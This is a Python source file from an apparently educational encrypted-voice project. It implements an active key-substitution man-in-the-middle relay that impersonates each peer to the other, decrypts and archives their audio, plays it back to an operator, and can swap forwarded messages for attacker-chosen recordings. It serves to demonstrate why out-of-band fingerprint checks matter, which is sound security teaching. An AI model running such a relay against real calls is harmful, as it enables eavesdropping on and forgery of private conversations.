"""Active key-substitution MITM relay (the "textbook" MITM attack).

Unlike TransparentRelay (which never touches the crypto), this relay runs
its *own* identity and does a full, independent handshake with each real
peer: towards A it claims to be B, towards B it claims to be A. Both real
peers end up sharing session keys with the relay, not with each other, so
the relay can decrypt every chunk, log/play the plaintext audio, and
re-encrypt it for the other side. This works unconditionally in insecure
mode, and in hardened mode it works UNLESS a human actually checks the
fingerprint shown in the GUI against the real peer's fingerprint out of
band (phone call, in person, a second channel) -- which is exactly the
point this project's write-up makes: no algorithm, by itself, can stop a
peer from simply handing out the wrong public key on first contact. Only
an out-of-band identity check can.
"""
import socket
import threading
import time

from securevoice.audio_io import save_wav
from securevoice.config import CAPTURE_DIR
from securevoice.net.voice_link import VoiceLink
import os


class ActiveKeySubRelay:
    def __init__(self, upstream_host: str, upstream_port: int, listen_port: int,
                 mode: str, pin: str = "4821", on_event=print, on_fingerprint=None):
        self.upstream_host = upstream_host
        self.upstream_port = upstream_port
        self.listen_port = listen_port
        self.mode = mode
        self.pin = pin
        self.on_event = on_event
        self.on_fingerprint = on_fingerprint   # usually: always return True (attacker doesn't care about warnings)

        self.link_to_a = VoiceLink("mitm", "sender", mode, pin, on_fingerprint=self.on_fingerprint, on_event=self._tag("A"))
        self.link_to_b = VoiceLink("mitm", "receiver", mode, pin, on_fingerprint=self.on_fingerprint, on_event=self._tag("B"))
        self._capture_idx = 0
        self.connected = False
        self.intercepted_count = 0
        self.substitute_path: str | None = None   # set by the GUI: replace every forwarded message with this .wav
        self.substitute_once = False               # if True, substitute_path is consumed after ONE message then cleared
        self.last_pcm: bytes | None = None         # most recently decrypted plaintext, for the "listen live" button
        self.last_label: str | None = None         # which direction it came from ("A->B" / "B->A")

        # Browsable intercepted-message list ("ask #3"): every message this
        # relay has fully decrypted this run, always playable on demand --
        # the active relay has the real keys to both sides by design, so
        # (unlike the passive relay) there is never a "can't decrypt" case
        # here. The operator can listen to each ORIGINAL message at their
        # leisure before deciding what substitute_path/substitute_once
        # should do to the *next* message -- substitution can only ever act
        # going forward, never retroactively on a message already forwarded
        # (that is the real capability of a live MITM: you can't un-send a
        # packet already relayed).
        self.intercepted_items: list[dict] = []
        self._item_seq = 0
        # Bug fix: this relay used to only hook on_message_pcm, so a message
        # was fully decrypted+buffered THEN re-sent as one block at END --
        # fine for a short push-to-talk message, but for a live call (no
        # END until hangup) the other side heard total silence for the
        # whole call, then one huge burst at the end, and anything past
        # MAX_MESSAGE_SECONDS was silently dropped by the receiving
        # VoiceLink's overflow guard. Now each chunk is forwarded live as
        # it arrives (true real-time relay) UNLESS a .wav substitution is
        # armed for that message, in which case we fall back to the
        # original buffer-then-decide-then-send behavior (substitution is
        # inherently a "replace the whole message" feature and can't be
        # decided chunk-by-chunk before the message is complete). Tracked
        # per direction so a message/call started before the user ticked
        # the substitution checkbox is finished the way it started.
        self._live_forwarded = {"A->B": False, "B->A": False}

    def _tag(self, who):
        def _ev(level, msg):
            self.on_event(level, f"[mitm<->{who}] {msg}")
        return _ev

    def run(self) -> None:
        self.on_event("WARNING", "ACTIVE ATTACK: starting full key-substitution MITM "
                                  "(presenting our own identity to both real peers)")
        t_a = threading.Thread(target=self.link_to_a.listen_and_accept, args=("0.0.0.0", self.listen_port), daemon=True)
        t_a.start()
        time.sleep(0.3)
        self.link_to_b.connect_out(self.upstream_host, self.upstream_port)
        t_a.join()
        self.connected = True

        self.link_to_a.start_receiving(
            lambda pcm: self._forward(pcm, self.link_to_b, "A->B"),
            on_live_chunk=lambda chunk: self._forward_live_chunk(chunk, self.link_to_b, "A->B"),
            on_end=lambda total: self._forward_end(total, self.link_to_b, "A->B"),
        )
        self.link_to_b.start_receiving(
            lambda pcm: self._forward(pcm, self.link_to_a, "B->A"),
            on_live_chunk=lambda chunk: self._forward_live_chunk(chunk, self.link_to_a, "B->A"),
            on_end=lambda total: self._forward_end(total, self.link_to_a, "B->A"),
        )

    def _forward_live_chunk(self, pcm_chunk: bytes, outgoing_link: VoiceLink, label: str) -> None:
        """Called for EVERY chunk the instant it is decrypted -- this is
        what makes a live call through the active relay actually real-time.
        Skipped only while a .wav substitution is armed (see __init__), so
        that feature keeps working exactly as before."""
        if self.substitute_path:
            return
        self._live_forwarded[label] = True
        try:
            outgoing_link.send_chunk(pcm_chunk)
        except OSError as e:
            self.on_event("WARNING", f"[{label}] live relay chunk failed: {e}")

    def _forward(self, pcm: bytes, outgoing_link: VoiceLink, label: str) -> None:
        """Fires on END for a message that fit under the MAX_MESSAGE_SECONDS
        buffering cap (see on_end/_forward_end for the past-the-cap case).
        Always saves+logs the full plaintext for the capture archive and
        the "listen live" button. Whether it also RE-SENDS that audio
        depends on whether this message was already relayed live chunk-by-
        chunk (see _forward_live_chunk): if so, _forward_end alone handles
        forwarding the END; if not (substitution was armed throughout),
        falls back to the original full-buffer substitute-then-send
        behavior."""
        self._capture_idx += 1
        self.intercepted_count += 1
        stamp = time.strftime("%Y%m%d_%H%M%S")
        path = os.path.join(CAPTURE_DIR, f"mitm_intercepted_{label.replace('>', '')}_{stamp}_{self._capture_idx}.wav")
        save_wav(path, pcm)
        self.on_event("WARNING", f"ACTIVE ATTACK: fully decrypted a {label} message "
                                  f"({len(pcm)} bytes of raw audio) -> saved to {path}")
        self.last_pcm = pcm
        self.last_label = label
        self._item_seq += 1
        self.intercepted_items.append({"id": self._item_seq, "label": label, "t": time.time(), "pcm": pcm})

        if self._live_forwarded[label]:
            # Already relayed live, chunk-by-chunk; on_end (always fires,
            # even past the MAX_MESSAGE_SECONDS buffering cap this
            # on_message_pcm callback is itself subject to) sends the END
            # and resets the flag -- nothing more to do here.
            return

        out_pcm = pcm
        if self.substitute_path:
            try:
                from securevoice.audio_io import load_wav_pcm
                out_pcm = load_wav_pcm(self.substitute_path)
                self.on_event("WARNING", f"ACTIVE ATTACK: substituted the {label} message with "
                                          f"{self.substitute_path} before forwarding it on")
            except OSError as e:
                self.on_event("WARNING", f"could not load substitute file {self.substitute_path}: {e}, "
                                          f"forwarding the real message instead")
            if self.substitute_once:
                self.substitute_path = None
                self.substitute_once = False

        outgoing_link.send_message(out_pcm)

    def _forward_end(self, total_bytes, outgoing_link: VoiceLink, label: str) -> None:
        """Fires on EVERY END, even one that arrives after on_message_pcm's
        own MAX_MESSAGE_SECONDS buffering cap suppressed `_forward` for this
        message (a live call longer than that cap) -- without this, a long
        live call relayed live chunk-by-chunk would never get its END
        forwarded, leaving the outgoing side's message assembly hanging.
        Only acts when `_forward_live_chunk` actually sent at least one
        chunk for this message; otherwise `_forward` (if it ran) already
        sent the whole message+END itself via send_message."""
        if self._live_forwarded[label]:
            self._live_forwarded[label] = False
            try:
                outgoing_link.send_end(total_bytes=total_bytes if isinstance(total_bytes, int) else None)
            except OSError as e:
                self.on_event("WARNING", f"[{label}] live relay END failed: {e}")

    def play_last(self) -> bool:
        """Lets the attacker operator listen to the most recently intercepted
        plaintext audio on demand (the GUI's "Play Last Intercepted Message"
        button), instead of only knowing a .wav was saved to disk. Only
        meaningful on THIS relay (the full key-substitution MITM), because it
        is the only one that ever holds a session key -- TransparentRelay
        never decrypts anything, by design, so it has no content to play."""
        if not self.last_pcm:
            return False
        from securevoice.audio_io import play_pcm
        play_pcm(self.last_pcm)
        self.on_event("WARNING", f"ACTIVE ATTACK: operator played back the last intercepted "
                                  f"{self.last_label} message live through the MITM laptop's speakers")
        return True

    def list_items(self) -> list[dict]:
        """Metadata only (no pcm) for the GUI's intercepted-message Listbox."""
        return [{k: v for k, v in it.items() if k != "pcm"} for it in self.intercepted_items]

    def get_item_pcm(self, item_id: int) -> bytes | None:
        for it in self.intercepted_items:
            if it["id"] == item_id:
                return it["pcm"]
        return None

    def play_item(self, item_id: int) -> bool:
        pcm = self.get_item_pcm(item_id)
        if not pcm:
            return False
        from securevoice.audio_io import play_pcm
        play_pcm(pcm)
        self.on_event("WARNING", f"ACTIVE ATTACK: operator played back original intercepted item #{item_id}")
        return True

    def close(self) -> None:
        self.link_to_a.close()
        self.link_to_b.close()
